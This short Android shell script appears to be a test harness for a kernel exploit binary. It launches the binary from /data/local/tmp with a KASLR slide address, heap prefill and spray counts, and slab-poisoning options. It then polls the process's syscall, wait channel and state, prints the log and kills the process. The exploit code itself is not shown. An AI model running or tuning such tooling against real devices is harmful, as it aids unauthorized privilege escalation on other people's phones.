#!/system/bin/sh
cd /data/local/tmp
./t98260 --slide 0x2738880000 --target bootid --prefill 14000 \
    --pushers 90 --msf-pre 200 --msf-slabs 10 --msf-stages 1 --msf-stage-ms 0 \
    --spray 400 --poisonall --rounds 1 > /data/local/tmp/h.log 2>&1 &
TPID=$!
for i in 1 2 3; do
  sleep 3
  echo "--- t$i syscall: $(cat /proc/$TPID/syscall 2>/dev/null)"
  echo "    wchan: $(cat /proc/$TPID/wchan 2>/dev/null)"
  echo "    stat: $(awk '{print "state="$3" utime="$14" stime="$15}' /proc/$TPID/stat 2>/dev/null)"
done
echo "--- log"
tail -4 /data/local/tmp/h.log
kill -9 $TPID 2>/dev/null
echo done
